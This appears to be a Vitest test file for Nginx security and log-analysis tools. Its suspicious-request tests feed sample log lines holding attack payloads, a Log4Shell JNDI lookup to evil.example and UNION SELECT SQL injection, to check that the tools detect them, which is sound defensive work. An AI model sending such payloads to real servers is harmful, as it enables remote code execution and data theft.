/* Analyzer, log and diagnostic Nginx tools: registration, golden results on realistic fixtures, and public mode with a mocked scanner. */
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import manifest from "../nginx-tools-manifest.json";

const scanHttp = vi.fn();
const scanTls = vi.fn();
const scanDns = vi.fn();
vi.mock("@/features/scanner/scanner.service", async () => {
  const actual = await vi.importActual<typeof import("@/features/scanner/scanner.service")>("@/features/scanner/scanner.service");
  return {
    ...actual,
    scanHttp: (...a: unknown[]) => scanHttp(...a),
    scanTls: (...a: unknown[]) => scanTls(...a),
    scanDns: (...a: unknown[]) => scanDns(...a),
  };
});

import { ScanError } from "@/features/scanner";
import { SCAN_ENGINES, SCAN_TOOLS } from "../scan-tools";
import { isScanReport, type ScanReport } from "../analyze/report-model";
import {
  ACCESS_LOG,
  ACCESS_LOG_JSON,
  CURL_IL_REDIRECTS,
  CURL_I_GOOD,
  CURL_I_WEAK,
  CURL_V,
  DIG_ANSWER,
  ERROR_LOG,
  NGX_PLUS_JSON,
  PEM_LEAF,
  PEM_ROOT,
  PEM_SELF_SIGNED,
  S_CLIENT,
  STUB_DROPPING,
} from "./fixtures/scan-fixtures";

const run = async (slug: string, options: Record<string, unknown>, extra: { files?: File[]; text?: string } = {}): Promise<ScanReport> => {
  const out = await SCAN_ENGINES[slug]!({ text: extra.text ?? "", options, ...(extra.files ? { files: extra.files } : {}) });
  expect(isScanReport(out)).toBe(true);
  return out as ScanReport;
};
const ids = (r: ScanReport) => r.findings.map((f) => f.id);
const local = (slug: string, input: string, more: Record<string, unknown> = {}) => run(slug, { mode: "local", input, ...more });

const MINE = [
  "nginx-security-headers-scanner",
  "nginx-ssl-certificate-checker",
  "nginx-ssl-certificate-expiry-checker",
  "nginx-content-security-policy-validator",
  "nginx-cookie-security-checker",
  "nginx-access-log-analyzer",
  "nginx-error-log-analyzer",
  "nginx-http-status-code-analyzer",
  "nginx-request-traffic-analyzer",
  "nginx-response-time-analyzer",
  "nginx-ip-traffic-analyzer",
  "nginx-status-analyzer",
  "nginx-upstream-response-analyzer",
  "nginx-suspicious-request-analyzer",
  "nginx-website-availability-checker",
  "nginx-http-header-checker",
  "nginx-http-response-checker",
  "nginx-http-redirect-checker",
  "nginx-http-protocol-checker",
  "nginx-dns-lookup",
  "nginx-ssl-chain-checker",
  "nginx-tls-protocol-checker",
  "nginx-version-checker",
  "nginx-mime-type-checker",
  "nginx-compression-checker",
  "nginx-cache-header-checker",
  "nginx-cors-header-tester",
  "nginx-localhost-header-analyzer",
  "nginx-error-troubleshooter",
];

beforeEach(() => {
  vi.useFakeTimers({ toFake: ["Date"] });
  vi.setSystemTime(new Date("2026-12-24T00:00:00Z"));
  scanHttp.mockReset();
  scanTls.mockReset();
  scanDns.mockReset();
});
afterEach(() => vi.useRealTimers());

describe("registration", () => {
  it("registers the 29 analyzer and diagnostic slugs, all in the manifest", () => {
    const manifestSlugs = new Set((manifest as { tools: { slug: string }[] }).tools.map((t) => t.slug));
    expect(SCAN_TOOLS.map((t) => t.slug).sort()).toEqual([...MINE].sort());
    for (const s of MINE) expect(manifestSlugs.has(s)).toBe(true);
  });

  it("gives every tool an engine and option specs", () => {
    for (const t of SCAN_TOOLS) {
      expect(typeof SCAN_ENGINES[t.slug]).toBe("function");
      expect(t.options.length).toBeGreaterThan(0);
    }
  });

  it("runs every tool on its default sample without network", async () => {
    for (const t of SCAN_TOOLS) {
      const defaults = Object.fromEntries(t.options.filter((o) => o.default !== undefined).map((o) => [o.name, o.default]));
      const options: Record<string, unknown> = {
        ...defaults,
        ...(t.sample?.options ?? {}),
        ...(defaults.mode !== undefined ? { mode: "local" } : {}),
      };
      const rep = await run(t.slug, options, { text: String(options.input ?? "") });
      expect(rep.findings.length + rep.tables.length, t.slug).toBeGreaterThan(0);
    }
    expect(scanHttp).not.toHaveBeenCalled();
  });
});

describe("security headers, CSP, cookies", () => {
  it("flags the weak header set", async () => {
    const r = await local("nginx-security-headers-scanner", CURL_I_WEAK);
    expect(ids(r)).toEqual(
      expect.arrayContaining(["HSTS_SHORT", "CSP_WEAK", "XFO_MISSING", "REFERRER_MISSING", "SERVER_VERSION", "X_POWERED_BY", "XCTO_OK"]),
    );
    expect(r.verdict.level).toBe("bad");
  });

  it("gives the good header set a clean score", async () => {
    const r = await local("nginx-security-headers-scanner", CURL_I_GOOD);
    expect(r.findings.filter((f) => f.severity === "high" || f.severity === "critical")).toEqual([]);
    expect(r.score).toBeGreaterThanOrEqual(90);
    expect(ids(r)).toContain("HSTS_OK");
  });

  it("validates a CSP with evidence", async () => {
    const r = await local(
      "nginx-content-security-policy-validator",
      "Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline' unsafe-eval https: *; img-src * data:",
    );
    expect(ids(r)).toEqual(
      expect.arrayContaining([
        "CSP_SCRIPT_UNSAFE_INLINE",
        "CSP_UNQUOTED_KEYWORD",
        "CSP_WILDCARD",
        "CSP_SCHEME_SOURCE",
        "CSP_BASE_URI",
        "CSP_FRAME_ANCESTORS",
        "CSP_OBJECT_SRC",
      ]),
    );
    expect(r.findings.find((f) => f.id === "CSP_SCRIPT_UNSAFE_INLINE")!.evidence).toContain("script-src");
  });

  it("accepts a strict CSP", async () => {
    const r = await local(
      "nginx-content-security-policy-validator",
      "default-src 'none'; script-src 'self' 'nonce-r4nd0m'; style-src 'self'; img-src 'self'; connect-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'; form-action 'self'; report-to csp",
    );
    expect(r.findings.filter((f) => f.severity === "high" || f.severity === "medium")).toEqual([]);
    expect(ids(r)).toContain("CSP_GOOD");
  });

  it("checks cookie flags", async () => {
    const r = await local(
      "nginx-cookie-security-checker",
      "Set-Cookie: PHPSESSID=3f9a1c; path=/\nSet-Cookie: __Host-sid=abc; Secure; HttpOnly; Path=/; SameSite=Lax\nSet-Cookie: x=1; SameSite=None",
    );
    expect(ids(r)).toEqual(
      expect.arrayContaining(["COOKIE_NO_SECURE", "COOKIE_NO_HTTPONLY", "COOKIE_NO_SAMESITE", "COOKIE_NONE_NO_SECURE", "COOKIE_OK"]),
    );
    expect(r.tables[0]!.rows).toHaveLength(3);
  });
});

describe("certificates (real PEM generated with openssl)", () => {
  it("reads a self-signed certificate", async () => {
    const r = await local("nginx-ssl-certificate-checker", PEM_SELF_SIGNED, { target: "test.example.com" });
    expect(ids(r)).toEqual(expect.arrayContaining(["CERT_SELF_SIGNED", "CERT_EXPIRY_OK", "CERT_HOST_OK"]));
    const row = r.tables[0]!.rows[0]!;
    expect(String(row[2])).toContain("test.example.com");
    expect(String(row[6])).toContain("RSA 2048");
    expect(row[5]).toBe(364);
  });

  it("detects a host name mismatch and handles wildcards by one label", async () => {
    expect(ids(await local("nginx-ssl-certificate-checker", PEM_SELF_SIGNED, { target: "other.example.org" }))).toContain(
      "CERT_HOST_MISMATCH",
    );
    expect(ids(await local("nginx-ssl-certificate-checker", PEM_SELF_SIGNED, { target: "a.test.example.com" }))).toContain("CERT_HOST_OK");
    expect(ids(await local("nginx-ssl-certificate-checker", PEM_SELF_SIGNED, { target: "a.b.test.example.com" }))).toContain(
      "CERT_HOST_MISMATCH",
    );
  });

  it("warns about expiry within 30 days and reports expired", async () => {
    const r = await local("nginx-ssl-certificate-expiry-checker", PEM_LEAF);
    expect(ids(r)).toContain("CERT_EXPIRES_30");
    expect(r.tables[0]!.rows[0]![3]).toBe("renew");
    vi.setSystemTime(new Date("2027-02-01T00:00:00Z"));
    const e = await local("nginx-ssl-certificate-expiry-checker", PEM_LEAF);
    expect(ids(e)).toContain("CERT_EXPIRED");
    expect(e.verdict.level).toBe("bad");
  });

  it("checks chain order and completeness", async () => {
    expect(ids(await local("nginx-ssl-chain-checker", `${PEM_LEAF}\n${PEM_ROOT}`))).toContain("CHAIN_LINKED");
    expect(ids(await local("nginx-ssl-chain-checker", `${PEM_ROOT}\n${PEM_LEAF}`))).toContain("CHAIN_ORDER");
    expect(ids(await local("nginx-ssl-chain-checker", PEM_LEAF))).toContain("ONLY_LEAF");
  });

  it("reads openssl s_client text without PEM", async () => {
    expect(ids(await local("nginx-tls-protocol-checker", S_CLIENT))).toEqual(expect.arrayContaining(["PROTOCOL_OK", "VERIFY"]));
    expect(ids(await local("nginx-ssl-certificate-checker", S_CLIENT, { target: "example.com" }))).toContain("VERIFY_FAILED");
  });

  it("rejects text that has no certificate", async () => {
    await expect(local("nginx-ssl-certificate-checker", "hello")).rejects.toThrow(/No certificate/);
  });
});

describe("HTTP diagnostics from pasted curl output", () => {
  it("follows a redirect chain", async () => {
    const r = await local("nginx-http-redirect-checker", CURL_IL_REDIRECTS);
    expect(r.tables[0]!.rows).toHaveLength(3);
    expect(ids(r)).toContain("REDIRECT_CHAIN");
    expect(r.summary.redirects).toBe(2);
  });

  it("detects HTTP/2 and TLS from curl -v", async () => {
    expect(ids(await local("nginx-http-protocol-checker", CURL_V))).toEqual(expect.arrayContaining(["H2_OK", "TLS_OK", "H3_OFF"]));
  });

  it("judges CORS against the Origin of the request", async () => {
    expect(ids(await local("nginx-cors-header-tester", CURL_V, { origin: "https://app.example.org" }))).toContain("CORS_STAR_CREDS");
    expect(
      ids(
        await local("nginx-cors-header-tester", "HTTP/1.1 200 OK\nAccess-Control-Allow-Origin: https://app.example.org\nVary: Origin\n", {
          origin: "https://app.example.org",
        }),
      ),
    ).toContain("CORS_MATCH");
    expect(
      ids(
        await local("nginx-cors-header-tester", "HTTP/1.1 200 OK\nAccess-Control-Allow-Origin: https://other.example.org\n", {
          origin: "https://app.example.org",
        }),
      ),
    ).toEqual(expect.arrayContaining(["CORS_MISMATCH", "CORS_NO_VARY"]));
  });

  it("checks cache headers", async () => {
    expect(
      ids(
        await local(
          "nginx-cache-header-checker",
          "HTTP/2 200\ncontent-type: application/javascript\ncache-control: no-cache, max-age=31536000\n",
        ),
      ),
    ).toEqual(expect.arrayContaining(["CACHE_NOCACHE_MAXAGE", "NO_VALIDATOR"]));
    expect(
      ids(await local("nginx-cache-header-checker", 'HTTP/2 200\ncontent-type: text/html\ncache-control: max-age=86400\netag: "a"\n')),
    ).toContain("HTML_LONG");
  });

  it("checks MIME type against the extension", async () => {
    const r = await local("nginx-mime-type-checker", "HTTP/1.1 200 OK\nContent-Type: application/octet-stream\n", {
      target: "https://example.com/app.js",
    });
    expect(ids(r)).toEqual(expect.arrayContaining(["MIME_NO_NOSNIFF"]));
    expect(r.summary.contentType).toBe("application/octet-stream");
  });

  it("checks compression of a pasted response", async () => {
    expect(
      ids(await local("nginx-compression-checker", "HTTP/2 200\ncontent-type: text/html\ncontent-encoding: br\nvary: Accept-Encoding\n")),
    ).toContain("ENCODED");
    expect(ids(await local("nginx-compression-checker", "HTTP/2 200\ncontent-type: application/json\n"))).toContain("NOT_ENCODED");
  });

  it("parses timing from the curl -w line for availability", async () => {
    const r = await local(
      "nginx-website-availability-checker",
      "HTTP/2 200\ncontent-type: text/html\n\ncode=200 dns=0.012 connect=0.030 tls=0.061 ttfb=0.105 total=2.160",
      { slowMs: 1500 },
    );
    expect(ids(r)).toEqual(expect.arrayContaining(["UP", "SLOW"]));
    expect(r.summary.responseMs).toBe(2160);
  });

  it("flags header problems and lists every header", async () => {
    const r = await local(
      "nginx-http-header-checker",
      "HTTP/1.1 200 OK\nServer: nginx\nX-XSS-Protection: 1; mode=block\nContent-Type: text/html\nX-Frame-Options: DENY\nX-Frame-Options: DENY\n",
    );
    expect(ids(r)).toEqual(expect.arrayContaining(["HDR_DEPRECATED", "HDR_DUPLICATE"]));
    expect(r.tables[0]!.rows.length).toBe(5);
  });

  it("explains the response status", async () => {
    const r = await local("nginx-http-response-checker", "HTTP/1.1 502 Bad Gateway\nContent-Type: text/html\n");
    expect(ids(r)).toContain("STATUS_502");
    expect(r.findings[0]!.severity).toBe("critical");
  });

  it("analyzes localhost headers without HSTS noise", async () => {
    const r = await local(
      "nginx-localhost-header-analyzer",
      "> GET / HTTP/1.1\n> Host: localhost:8080\n< HTTP/1.1 200 OK\n< X-Powered-By: Express\n< X-Forwarded-For: 10.0.0.5\n",
    );
    expect(ids(r)).toContain("X_POWERED_BY");
    expect(ids(r)).not.toContain("HSTS_MISSING");
    expect(ids(r)).toContain("LEAK_x-forwarded-for");
  });

  it("requires pasted text in local mode", async () => {
    await expect(local("nginx-http-header-checker", "")).rejects.toThrow(/Paste/);
  });
});

describe("nginx version checker", () => {
  it("knows old versions are end of life with advisories", async () => {
    const r = await local("nginx-version-checker", "nginx version: nginx/1.18.0 (Ubuntu)");
    expect(ids(r)).toEqual(expect.arrayContaining(["EOL", "CVE-2021-23017", "CVE-2022-41741"]));
    expect(r.findings.find((f) => f.id === "CVE-2021-23017")!.fix).toContain("1.20.1");
  });

  it("accepts the current mainline, hidden version and OpenResty", async () => {
    const r = await local("nginx-version-checker", "Server: nginx/1.29.2");
    expect(ids(r)).not.toContain("EOL");
    expect(ids(await local("nginx-version-checker", "Server: nginx"))).toContain("VERSION_HIDDEN");
    expect(ids(await local("nginx-version-checker", "Server: openresty/1.25.3.1"))).toContain("OPENRESTY");
  });
});

describe("DNS lookup", () => {
  it("parses dig output and checks records", async () => {
    const r = await local("nginx-dns-lookup", DIG_ANSWER, { types: "A MX TXT NS" });
    expect(r.tables[0]!.rows.map((x) => x[0])).toEqual(expect.arrayContaining(["A", "MX", "TXT", "NS"]));
    expect(ids(r)).toContain("ONE_NS");
    expect(
      ids(
        await local("nginx-dns-lookup", "example.com. 300 IN MX 10 mail.example.com.\nexample.com. 300 IN A 192.0.2.1", {
          types: "A MX TXT",
        }),
      ),
    ).toContain("NO_SPF");
  });
});

describe("error troubleshooter and error log analyzer", () => {
  it("matches known error lines to cause and fix", async () => {
    const r = await run("nginx-error-troubleshooter", { input: ERROR_LOG });
    expect(ids(r)).toEqual(expect.arrayContaining(["UPSTREAM_REFUSED", "FILE_NOT_FOUND", "ADDRESS_IN_USE"]));
    expect(r.findings.find((f) => f.id === "UPSTREAM_REFUSED")!.title).toContain("x2");
    expect(r.findings.find((f) => f.id === "UPSTREAM_REFUSED")!.fix).toContain("ss -ltnp");
  });

  it("has unique pattern ids and complete entries", async () => {
    const { ERROR_PATTERNS } = await import("../diagnose/troubleshoot-db");
    expect(new Set(ERROR_PATTERNS.map((p) => p.id)).size).toBe(ERROR_PATTERNS.length);
    for (const p of ERROR_PATTERNS) {
      expect(p.cause.length, p.id).toBeGreaterThan(20);
      expect(p.fixes.length, p.id).toBeGreaterThan(0);
    }
  });

  it("analyzes an error log", async () => {
    const r = await run("nginx-error-log-analyzer", { input: ERROR_LOG });
    expect(r.summary.parsed).toBe(4);
    expect(r.summary.criticalLines).toBe(1);
    expect(ids(r)).toContain("UPSTREAM_REFUSED");
  });
});

describe("access log analyzers", () => {
  it("summarizes the access log", async () => {
    const r = await run("nginx-access-log-analyzer", { input: ACCESS_LOG });
    expect(r.summary.requests).toBe(10);
    expect(r.summary.errors5xx).toBe(2);
    expect(r.summary.uniqueIPs).toBe(6);
    expect(ids(r)).toContain("RATE_5XX");
    expect(r.tables.find((t) => t.title === "Status codes")!.rows.find((x) => x[0] === 502)![2]).toBe(1);
  });

  it("detects JSON lines automatically and supports a custom log_format", async () => {
    const j = await run("nginx-access-log-analyzer", { input: ACCESS_LOG_JSON });
    expect(j.summary.format).toBe("json");
    expect(j.summary.requests).toBe(2);
    const c = await run("nginx-access-log-analyzer", {
      input: '203.0.113.9 [23/Dec/2026:02:10:11 +0000] "GET /x HTTP/1.1" 404 12 0.5',
      format: "custom",
      logFormat: '$remote_addr [$time_local] "$request" $status $body_bytes_sent $request_time',
    });
    expect(c.summary.requests).toBe(1);
    expect(c.summary.errors4xx).toBe(1);
  });

  it("refuses logs it cannot parse", async () => {
    await expect(run("nginx-access-log-analyzer", { input: "this is not a log line\nneither is this" })).rejects.toThrow(
      /No line could be parsed/,
    );
  });

  it("analyzes status codes with top paths", async () => {
    const r = await run("nginx-http-status-code-analyzer", { input: ACCESS_LOG });
    expect(ids(r)).toEqual(expect.arrayContaining(["STATUS_502", "STATUS_404"]));
    expect(r.tables.some((t) => t.title === "Top paths returning 404")).toBe(true);
  });

  it("computes response time percentiles and explains missing timing", async () => {
    const r = await run("nginx-response-time-analyzer", { input: ACCESS_LOG });
    expect(r.summary.timedRequests).toBe(10);
    expect(ids(r)).toContain("TIMEOUT_HITS");
    const n = await run("nginx-response-time-analyzer", {
      input: '1.2.3.4 - - [23/Dec/2026:02:10:11 +0000] "GET / HTTP/1.1" 200 5 "-" "x"',
    });
    expect(ids(n)).toContain("NO_REQUEST_TIME");
    expect(n.findings[0]!.fix).toContain("$request_time");
  });

  it("builds a traffic timeline and profiles IPs", async () => {
    const t = await run("nginx-request-traffic-analyzer", { input: ACCESS_LOG });
    expect(t.charts[0]!.items.reduce((a, i) => a + i.value, 0)).toBe(10);
    const ip = await run("nginx-ip-traffic-analyzer", { input: ACCESS_LOG });
    expect(ip.tables[0]!.rows[0]![1]).toBe(2);
    const priv = Array.from(
      { length: 5 },
      (_, i) => `172.18.0.1 - - [23/Dec/2026:02:10:1${i} +0000] "GET /${i} HTTP/1.1" 200 5 "-" "x"`,
    ).join("\n");
    expect(ids(await run("nginx-ip-traffic-analyzer", { input: priv }))).toContain("PRIVATE_CLIENTS");
  });

  it("analyzes upstream retries and needs upstream fields", async () => {
    const r = await run("nginx-upstream-response-analyzer", { input: ACCESS_LOG });
    expect(r.summary.retried).toBe(1);
    expect(ids(r)).toContain("RETRIES");
    expect(
      ids(
        await run("nginx-upstream-response-analyzer", { input: '1.2.3.4 - - [23/Dec/2026:02:10:11 +0000] "GET / HTTP/1.1" 200 5 "-" "x"' }),
      ),
    ).toContain("NO_UPSTREAM");
  });

  it("streams a large file in chunks with progress", async () => {
    const big = Array.from(
      { length: 60_000 },
      (_, i) =>
        `10.0.${i % 200}.${i % 250} - - [23/Dec/2026:02:${String(i % 60).padStart(2, "0")}:11 +0000] "GET /p/${i % 50} HTTP/1.1" 200 100 "-" "x"`,
    ).join("\n");
    const file = new File([big], "access.log", { type: "text/plain" });
    vi.useRealTimers();
    const out = (await SCAN_ENGINES["nginx-access-log-analyzer"]!({ text: "", options: {}, files: [file] })) as ScanReport;
    expect(out.summary.requests).toBe(60_000);
    expect(out.summary.source).toBe("access.log");
  }, 60_000);
});

describe("suspicious request analyzer", () => {
  it("reports attacks with the matched text as evidence", async () => {
    const r = await run("nginx-suspicious-request-analyzer", { input: ACCESS_LOG });
    expect(ids(r)).toEqual(expect.arrayContaining(["SQLI", "SCANNER_UA", "SENSITIVE_FILE", "TRAVERSAL"]));
    const sqli = r.findings.find((f) => f.id === "SQLI")!;
    expect(sqli.evidence).toMatch(/198\.51\.100\.7.*UNION SELECT/i);
    expect(sqli.severity).toBe("high");
    expect(r.tables.find((t) => t.title.startsWith("Top"))!.rows[0]![0]).toBe("198.51.100.7");
  });

  it("does not flag normal traffic", async () => {
    const log = `203.0.113.9 - - [23/Dec/2026:02:10:11 +0000] "GET /search?q=select+a+good+hotel+from+paris HTTP/1.1" 200 100 "-" "Mozilla/5.0"\n203.0.113.9 - - [23/Dec/2026:02:10:12 +0000] "GET /blog/how-to-use-the-script-tag HTTP/1.1" 200 100 "-" "Mozilla/5.0"`;
    expect(ids(await run("nginx-suspicious-request-analyzer", { input: log }))).toEqual(["CLEAN"]);
  });

  it("detects brute force and log4shell, and marks 2xx answers critical", async () => {
    const lines = Array.from(
      { length: 12 },
      (_, i) =>
        `198.51.100.9 - - [23/Dec/2026:02:10:${String(i).padStart(2, "0")} +0000] "POST /wp-login.php HTTP/1.1" 200 4300 "-" "Mozilla/5.0"`,
    );
    lines.push('203.0.113.1 - - [23/Dec/2026:02:11:00 +0000] "GET /?x=${jndi:ldap://evil.example/a} HTTP/1.1" 404 10 "-" "Mozilla/5.0"');
    expect(ids(await run("nginx-suspicious-request-analyzer", { input: lines.join("\n"), bruteThreshold: 10 }))).toEqual(
      expect.arrayContaining(["BRUTE_FORCE", "LOG4SHELL"]),
    );
    const ok = await run("nginx-suspicious-request-analyzer", {
      input: '203.0.113.1 - - [23/Dec/2026:02:11:00 +0000] "GET /?id=1%20UNION%20SELECT%201,2 HTTP/1.1" 200 10 "-" "Mozilla/5.0"',
    });
    expect(ok.findings.find((f) => f.id === "SQLI")!.severity).toBe("critical");
  });
});

describe("nginx status analyzer", () => {
  it("finds dropped connections in stub_status and reads Plus JSON", async () => {
    const r = await run("nginx-status-analyzer", { mode: "local", input: STUB_DROPPING, capacity: 1024 });
    expect(r.summary.dropped).toBe(10);
    expect(ids(r)).toEqual(expect.arrayContaining(["DROPPED", "NEAR_LIMIT", "MANY_KEEPALIVE"]));
    expect(ids(await run("nginx-status-analyzer", { mode: "local", input: NGX_PLUS_JSON }))).toEqual(
      expect.arrayContaining(["PLUS_DROPPED", "PLUS_PEER_DOWN", "PLUS_ZONE_5XX"]),
    );
    await expect(run("nginx-status-analyzer", { mode: "local", input: "hello" })).rejects.toThrow(/neither/);
  });
});

describe("public mode (mocked scanner API)", () => {
  const okResult = (over: Record<string, unknown> = {}) => ({
    outcome: "OK",
    finalUrl: "https://example.com/",
    status: 200,
    statusText: "OK",
    protocol: "HTTP/1.1",
    http2Supported: true,
    http3Advertised: false,
    altSvc: null,
    remoteAddress: "93.184.216.34",
    tlsProtocol: "TLSv1.3",
    headers: [
      { name: "Server", value: "nginx/1.18.0" },
      { name: "Content-Type", value: "text/html" },
      { name: "Set-Cookie", value: "sid=1; Path=/" },
    ],
    contentType: "text/html",
    contentEncoding: null,
    contentLength: 10,
    bodyBytes: 10,
    bodyTruncated: false,
    bodySample: null,
    timing: { dnsMs: 5, connectMs: 20, tlsMs: 40, ttfbMs: 60, totalMs: 130 },
    redirectCount: 0,
    hops: [
      {
        index: 0,
        url: "https://example.com/",
        method: "GET",
        status: 200,
        location: null,
        remoteAddress: "93.184.216.34",
        tlsProtocol: "TLSv1.3",
        blocked: false,
        blockReason: null,
        timing: { dnsMs: 5, connectMs: 20, tlsMs: 40, ttfbMs: 60, totalMs: 130 },
      },
    ],
    totalMs: 130,
    ...over,
  });

  it("scans the real response and sends only the URL", async () => {
    scanHttp.mockResolvedValue(okResult());
    const r = await run("nginx-security-headers-scanner", { mode: "public", target: "example.com" });
    expect(scanHttp.mock.calls[0]![0]).toMatchObject({ url: "https://example.com/", method: "GET" });
    expect(Object.keys(scanHttp.mock.calls[0]![0]).sort()).toEqual(["followRedirects", "includeBody", "maxRedirects", "method", "url"]);
    expect(r.mode).toBe("public");
    expect(ids(r)).toEqual(expect.arrayContaining(["HSTS_MISSING", "SERVER_VERSION"]));
  });

  it("explains TARGET_NOT_ALLOWED and shows local commands instead of faking a result", async () => {
    scanHttp.mockRejectedValue(new ScanError({ code: "TARGET_NOT_ALLOWED", status: 403, reason: "ADDRESS_BLOCKED", message: "x" }));
    const r = await run("nginx-http-header-checker", { mode: "public", target: "http://127.0.0.1:8080/" });
    expect(ids(r)).toEqual(["TARGET_NOT_ALLOWED"]);
    expect(r.verdict.level).toBe("bad");
    expect(r.findings[0]!.detail).toMatch(/SSRF/);
    expect(r.commands.some((c) => c.command.includes("curl"))).toBe(true);
    expect(r.notes.join(" ")).toMatch(/local agent/);
    expect(r.score).toBeNull();
  });

  it("surfaces scan outcome codes and rate limiting", async () => {
    scanHttp.mockResolvedValue(okResult({ outcome: "TIMEOUT", status: null, headers: [] }));
    const r = await run("nginx-website-availability-checker", { mode: "public", target: "https://slow.example.com/" });
    expect(ids(r)).toEqual(["SCAN_TIMEOUT"]);
    scanHttp.mockRejectedValue(new ScanError({ code: "RATE_LIMITED", status: 429, reason: null, message: "slow down" }));
    await expect(run("nginx-http-header-checker", { mode: "public", target: "https://example.com/" })).rejects.toThrow(/Too many scans/);
  });

  it("rejects non-http targets before calling the API", async () => {
    await expect(run("nginx-http-header-checker", { mode: "public", target: "ftp://example.com/" })).rejects.toThrow(/http/);
    expect(scanHttp).not.toHaveBeenCalled();
  });

  it("uses the TLS scan for certificates, protocols and chain", async () => {
    scanTls.mockResolvedValue({
      outcome: "OK",
      host: "example.com",
      port: 443,
      remoteAddress: "93.184.216.34",
      negotiated: { protocol: "TLSv1.3", cipherSuite: "TLS_AES_256_GCM_SHA384", alpn: "h2" },
      alpn: { offered: ["h2"], negotiated: "h2", http2: true },
      certificates: [
        {
          index: 0,
          role: "LEAF",
          subject: "CN=example.com",
          issuer: "CN=R3",
          serialNumber: "0A",
          notBefore: "2026-10-01T00:00:00Z",
          notAfter: "2027-01-05T00:00:00Z",
          daysToExpiry: 12,
          expired: false,
          selfSigned: false,
          isCa: false,
          sans: [{ type: "DNS", value: "example.com" }],
          keyAlgorithm: "RSA",
          keySize: 2048,
          signatureAlgorithm: "SHA256withRSA",
          sha256Fingerprint: "AA",
          ocspUrls: [],
          crlUrls: [],
          caIssuerUrls: [],
        },
      ],
      daysToExpiry: 12,
      chainComplete: false,
      trust: { trusted: false, errorCode: "INCOMPLETE_CHAIN", hostnameMatches: true },
      protocols: { "TLSv1.0": true, "TLSv1.1": false, "TLSv1.2": true, "TLSv1.3": false },
      ciphers: { "TLSv1.2": [{ name: "TLS_RSA_WITH_AES_128_CBC_SHA", forwardSecrecy: false }] },
      hsts: { checked: true, present: false, header: null, maxAgeSeconds: null, includeSubDomains: false, preload: false },
      partial: false,
      timing: null,
    });
    const cert = await run("nginx-ssl-certificate-checker", { mode: "public", target: "example.com" });
    expect(ids(cert)).toEqual(expect.arrayContaining(["CERT_EXPIRES_14", "TRUST_INCOMPLETE_CHAIN", "CERT_HOST_OK"]));
    expect(scanTls.mock.calls[0]![0]).toMatchObject({ host: "example.com", port: 443 });
    expect(ids(await run("nginx-tls-protocol-checker", { mode: "public", target: "example.com" }))).toEqual(
      expect.arrayContaining(["TLSv1.0_ON", "TLS13_OFF", "NO_FS", "HSTS_OFF"]),
    );
    const chain = await run("nginx-ssl-chain-checker", { mode: "public", target: "example.com" });
    expect(ids(chain)).toContain("CHAIN_INCOMPLETE");
    expect(chain.findings[0]!.fix).toContain("fullchain.pem");
  });

  it("uses the DNS scan and refuses internal names clearly", async () => {
    scanDns.mockResolvedValue({
      name: "example.com",
      totalMs: 50,
      results: [
        { type: "A", status: "OK", records: [{ name: "example.com", ttl: 300, data: "93.184.216.34", fields: {} }] },
        { type: "CAA", status: "NODATA", records: [] },
      ],
    });
    const r = await run("nginx-dns-lookup", { mode: "public", target: "https://example.com/path", types: "A CAA" });
    expect(scanDns.mock.calls[0]![0]).toEqual({ name: "example.com", types: ["A", "CAA"] });
    expect(ids(r)).toContain("NO_CAA");
    scanDns.mockRejectedValue(new ScanError({ code: "TARGET_NOT_ALLOWED", status: 403, reason: "HOSTNAME_BLOCKED", message: "x" }));
    const blocked = await run("nginx-dns-lookup", { mode: "public", target: "intranet.local" });
    expect(ids(blocked)).toEqual(["TARGET_NOT_ALLOWED"]);
    expect(blocked.commands.some((c) => c.command.includes("dig"))).toBe(true);
  });

  it("compares three Accept-Encoding requests for compression", async () => {
    const res = (enc: string | null, bytes: number) =>
      okResult({
        headers: [
          { name: "Content-Type", value: "text/html" },
          ...(enc
            ? [
                { name: "Content-Encoding", value: enc },
                { name: "Vary", value: "Accept-Encoding" },
              ]
            : []),
        ],
        bodyBytes: bytes,
      });
    scanHttp.mockResolvedValueOnce(res(null, 10000)).mockResolvedValueOnce(res("gzip", 3000)).mockResolvedValueOnce(res("br", 2500));
    const r = await run("nginx-compression-checker", { mode: "public", target: "https://example.com/" });
    expect(scanHttp.mock.calls.map((c) => (c[0] as { headers: Record<string, string> }).headers["Accept-Encoding"])).toEqual([
      "identity",
      "gzip",
      "br",
    ]);
    expect(ids(r)).toEqual(expect.arrayContaining(["GZIP_OK", "BROTLI_OK"]));
    expect(r.findings.find((f) => f.id === "GZIP_OK")!.detail).toContain("70% smaller");
  });
});
